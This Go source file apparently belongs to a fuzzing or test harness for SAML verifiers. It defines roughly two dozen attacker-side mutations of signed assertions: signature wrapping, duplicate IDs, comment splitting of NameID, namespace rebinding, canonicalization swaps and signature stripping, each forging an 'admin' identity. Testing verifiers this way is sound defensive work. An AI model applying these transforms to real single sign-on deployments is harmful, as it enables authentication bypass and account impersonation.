package samlwrap

import (
	"strings"

	"github.com/beevik/etree"
)

// The attack operations act on a signed document (the attacker's side: the
// signature stays as the IdP made it, the structure around it changes). Each
// takes an argument byte that picks a variant. An operation that does not
// apply to the document returns false and changes nothing.

type attackOp struct {
	name string
	fn   func(root *etree.Element, arg byte) bool
}

func descend(e *etree.Element, ns, local string) *etree.Element {
	for _, c := range e.ChildElements() {
		if hasNS(c, ns, local) {
			return c
		}
		if r := descend(c, ns, local); r != nil {
			return r
		}
	}
	return nil
}

func textOf(e *etree.Element) string {
	var b strings.Builder
	for _, t := range e.Child {
		if cd, ok := t.(*etree.CharData); ok {
			b.WriteString(cd.Data)
		}
	}
	return b.String()
}

func setText(e *etree.Element, s string) {
	for _, c := range append([]etree.Token(nil), e.Child...) {
		e.RemoveChild(c)
	}
	e.SetText(s)
}

// signedAssertion is the genuine assertion: the first Assertion, at any depth,
// whose NameID carries no evil marker.
func signedAssertion(root *etree.Element) *etree.Element {
	var found *etree.Element
	var walk func(e *etree.Element)
	walk = func(e *etree.Element) {
		for _, c := range e.ChildElements() {
			if found != nil {
				return
			}
			if hasNS(c, nsAssert, "Assertion") {
				if n := descend(c, nsAssert, "NameID"); n != nil && !strings.Contains(textOf(n), evilMarker) {
					found = c
					return
				}
			}
			walk(c)
		}
	}
	walk(root)
	return found
}

func indexIn(parent *etree.Element, e *etree.Element) int {
	for i, c := range parent.Child {
		if c == etree.Token(e) {
			return i
		}
	}
	// not a direct child: insert at the end (never a negative index)
	return len(parent.Child)
}

// evilClone is an unsigned assertion for another identity. keepSig keeps a
// copy of the genuine Signature element (it then no longer verifies).
func evilClone(signedA *etree.Element, keepSig bool) *etree.Element {
	ev := signedA.Copy()
	ev.CreateAttr("ID", "_evil1")
	if n := descend(ev, nsAssert, "NameID"); n != nil {
		setText(n, "admin@"+evilMarker+".invalid")
	}
	for _, at := range descendAll(ev, nsAssert, "Attribute") {
		name := at.SelectAttrValue("Name", "")
		for _, v := range at.ChildElements() {
			switch name {
			case emailAttr:
				setText(v, "admin@"+evilMarker+".invalid")
			case groupAttr:
				setText(v, evilMarker+"-admin")
			}
		}
	}
	if !keepSig {
		for _, s := range ev.ChildElements() {
			if s.Tag == "Signature" {
				ev.RemoveChild(s)
			}
		}
	}
	return ev
}

func descendAll(e *etree.Element, ns, local string) []*etree.Element {
	var out []*etree.Element
	for _, c := range e.ChildElements() {
		if hasNS(c, ns, local) {
			out = append(out, c)
		}
		out = append(out, descendAll(c, ns, local)...)
	}
	return out
}

func newChild(like *etree.Element, local string) *etree.Element {
	e := etree.NewElement(local)
	e.Space = like.Space
	return e
}

// replaceWith puts repl where sa is.
func replaceWith(sa, repl *etree.Element) bool {
	p := sa.Parent()
	if p == nil {
		return false
	}
	i := indexIn(p, sa)
	p.RemoveChild(sa)
	p.InsertChildAt(i, repl)
	return true
}

func sigOf(root *etree.Element) *etree.Element {
	if sa := signedAssertion(root); sa != nil {
		for _, c := range sa.ChildElements() {
			if c.Tag == "Signature" {
				return c
			}
		}
	}
	for _, c := range root.ChildElements() {
		if c.Tag == "Signature" {
			return c
		}
	}
	return nil
}

var attackOps = []attackOp{
	{"evil-before", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil || sa.Parent() == nil {
			return false
		}
		sa.Parent().InsertChildAt(indexIn(sa.Parent(), sa), evilClone(sa, a&1 == 1))
		return true
	}},
	{"evil-after", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil || sa.Parent() == nil {
			return false
		}
		sa.Parent().InsertChildAt(indexIn(sa.Parent(), sa)+1, evilClone(sa, a&1 == 1))
		return true
	}},
	{"wrap-extensions", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil || sa.Parent() == nil {
			return false
		}
		ev := evilClone(sa, a&1 == 1)
		if !replaceWith(sa, ev) {
			return false
		}
		ext := newChild(r, "Extensions")
		ext.AddChild(sa)
		r.InsertChildAt(0, ext)
		return true
	}},
	{"wrap-advice", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil {
			return false
		}
		ev := evilClone(sa, a&1 == 1)
		if !replaceWith(sa, ev) {
			return false
		}
		adv := newChild(ev, "Advice")
		adv.AddChild(sa)
		ev.AddChild(adv)
		return true
	}},
	{"wrap-object", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil {
			return false
		}
		ev := evilClone(sa, false)
		if !replaceWith(sa, ev) {
			return false
		}
		sig := etree.NewElement("ds:Signature")
		sig.CreateAttr("xmlns:ds", nsDsig)
		obj := etree.NewElement("ds:Object")
		obj.AddChild(sa)
		sig.AddChild(obj)
		ev.InsertChildAt(1, sig)
		return true
	}},
	{"dup-id", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil || sa.Parent() == nil {
			return false
		}
		ev := evilClone(sa, a&1 == 1)
		ev.CreateAttr("ID", sa.SelectAttrValue("ID", ""))
		sa.Parent().InsertChildAt(indexIn(sa.Parent(), sa), ev)
		return true
	}},
	{"rename-signed", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil || sa.Parent() == nil {
			return false
		}
		ev := evilClone(sa, a&1 == 1)
		ev.CreateAttr("ID", sa.SelectAttrValue("ID", ""))
		sa.CreateAttr("ID", "_renamed")
		sa.Parent().InsertChildAt(indexIn(sa.Parent(), sa), ev)
		return true
	}},
	{"dup-signature", func(r *etree.Element, a byte) bool {
		s := sigOf(r)
		if s == nil || s.Parent() == nil {
			return false
		}
		s.Parent().InsertChildAt(indexIn(s.Parent(), s)+1, s.Copy())
		return true
	}},
	{"dup-signedinfo", func(r *etree.Element, a byte) bool {
		s := sigOf(r)
		if s == nil {
			return false
		}
		si := descend(s, nsDsig, "SignedInfo")
		if si == nil {
			return false
		}
		s.InsertChildAt(indexIn(s, si), si.Copy())
		return true
	}},
	{"extra-reference", func(r *etree.Element, a byte) bool {
		s := sigOf(r)
		if s == nil {
			return false
		}
		ref := descend(s, nsDsig, "Reference")
		if ref == nil {
			return false
		}
		c := ref.Copy()
		c.CreateAttr("URI", "#_evil1")
		ref.Parent().AddChild(c)
		return true
	}},
	{"swap-transforms", func(r *etree.Element, a byte) bool {
		s := sigOf(r)
		if s == nil {
			return false
		}
		ts := descend(s, nsDsig, "Transforms")
		if ts == nil || len(ts.ChildElements()) < 2 {
			return false
		}
		c := ts.ChildElements()
		first := c[0]
		ts.RemoveChild(first)
		ts.AddChild(first)
		return true
	}},
	{"canon-swap", func(r *etree.Element, a byte) bool {
		s := sigOf(r)
		if s == nil {
			return false
		}
		algs := []string{
			"http://www.w3.org/2001/10/xml-exc-c14n#", "http://www.w3.org/2001/10/xml-exc-c14n#WithComments",
			"http://www.w3.org/TR/2001/REC-xml-c14n-20010315", "http://www.w3.org/TR/2001/REC-xml-c14n-20010315#WithComments",
			"http://www.w3.org/2006/12/xml-c14n11",
		}
		var targets []*etree.Element
		for _, t := range descendAll(s, nsDsig, "Transform") {
			targets = append(targets, t)
		}
		if cm := descend(s, nsDsig, "CanonicalizationMethod"); cm != nil {
			targets = append(targets, cm)
		}
		if len(targets) == 0 {
			return false
		}
		t := targets[int(a>>3)%len(targets)]
		if strings.HasSuffix(t.SelectAttrValue("Algorithm", ""), "enveloped-signature") {
			return false
		}
		t.CreateAttr("Algorithm", algs[int(a)%len(algs)])
		return true
	}},
	{"ns-rebind-nameid", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil {
			return false
		}
		n := descend(sa, nsAssert, "NameID")
		if n == nil {
			return false
		}
		key := "xmlns"
		if n.Space != "" {
			key = "xmlns:" + n.Space
		}
		n.CreateAttr(key, "urn:evil:ns")
		return true
	}},
	{"ns-drop-decls", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil {
			return false
		}
		changed := false
		for _, at := range append([]etree.Attr(nil), sa.Attr...) {
			if at.Space == "xmlns" || (at.Space == "" && at.Key == "xmlns") {
				sa.RemoveAttr(at.FullKey())
				changed = true
			}
		}
		return changed
	}},
	{"comment-nameid", func(r *etree.Element, a byte) bool { return commentSplit(r, "NameID", a) }},
	{"comment-email", func(r *etree.Element, a byte) bool { return commentSplit(r, "AttributeValue", a) }},
	{"evil-subject", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil {
			return false
		}
		sub := descend(sa, nsAssert, "Subject")
		if sub == nil || sub.Parent() == nil {
			return false
		}
		ev := evilClone(sa, false)
		es := descend(ev, nsAssert, "Subject")
		if es == nil {
			return false
		}
		if a&1 == 0 {
			sub.Parent().InsertChildAt(indexIn(sub.Parent(), sub), es.Copy())
		} else {
			sub.Parent().InsertChildAt(indexIn(sub.Parent(), sub)+1, es.Copy())
		}
		return true
	}},
	{"evil-nameid", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil {
			return false
		}
		sub := descend(sa, nsAssert, "Subject")
		n := descend(sa, nsAssert, "NameID")
		if sub == nil || n == nil {
			return false
		}
		c := n.Copy()
		setText(c, "admin@"+evilMarker+".invalid")
		if a&1 == 0 {
			sub.InsertChildAt(indexIn(sub, n), c)
		} else {
			sub.InsertChildAt(indexIn(sub, n)+1, c)
		}
		return true
	}},
	{"evil-attributes", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil {
			return false
		}
		st := descend(sa, nsAssert, "AttributeStatement")
		if st == nil {
			return false
		}
		ev := evilClone(sa, false)
		es := descend(ev, nsAssert, "AttributeStatement")
		if es == nil {
			return false
		}
		if a&1 == 0 {
			sa.InsertChildAt(indexIn(sa, st), es.Copy())
		} else {
			sa.InsertChildAt(indexIn(sa, st)+1, es.Copy())
		}
		return true
	}},
	{"hoist-signature", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil {
			return false
		}
		var s *etree.Element
		for _, c := range sa.ChildElements() {
			if c.Tag == "Signature" {
				s = c
			}
		}
		if s == nil {
			return false
		}
		sa.RemoveChild(s)
		r.InsertChildAt(1, s)
		return true
	}},
	{"dup-assertion", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil || sa.Parent() == nil {
			return false
		}
		sa.Parent().InsertChildAt(indexIn(sa.Parent(), sa), sa.Copy())
		return true
	}},
	{"strip-signatures", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil || sa.Parent() == nil {
			return false
		}
		ev := evilClone(sa, false)
		replaceWith(sa, ev)
		for _, s := range descendAll(r, nsDsig, "Signature") {
			if s.Parent() != nil {
				s.Parent().RemoveChild(s)
			}
		}
		return true
	}},
	{"encrypted-wrapper", func(r *etree.Element, a byte) bool {
		sa := signedAssertion(r)
		if sa == nil || sa.Parent() == nil {
			return false
		}
		enc := newChild(sa, "EncryptedAssertion")
		enc.AddChild(evilClone(sa, a&1 == 1))
		sa.Parent().InsertChildAt(indexIn(sa.Parent(), sa), enc)
		return true
	}},
}

func commentSplit(r *etree.Element, local string, a byte) bool {
	sa := signedAssertion(r)
	if sa == nil {
		return false
	}
	n := descend(sa, nsAssert, local)
	if n == nil {
		return false
	}
	txt := textOf(n)
	if txt == "" {
		return false
	}
	k := int(a) % (len(txt) + 1)
	for _, c := range append([]etree.Token(nil), n.Child...) {
		n.RemoveChild(c)
	}
	n.CreateCharData(txt[:k])
	n.CreateComment("x")
	n.CreateCharData(txt[k:])
	return true
}
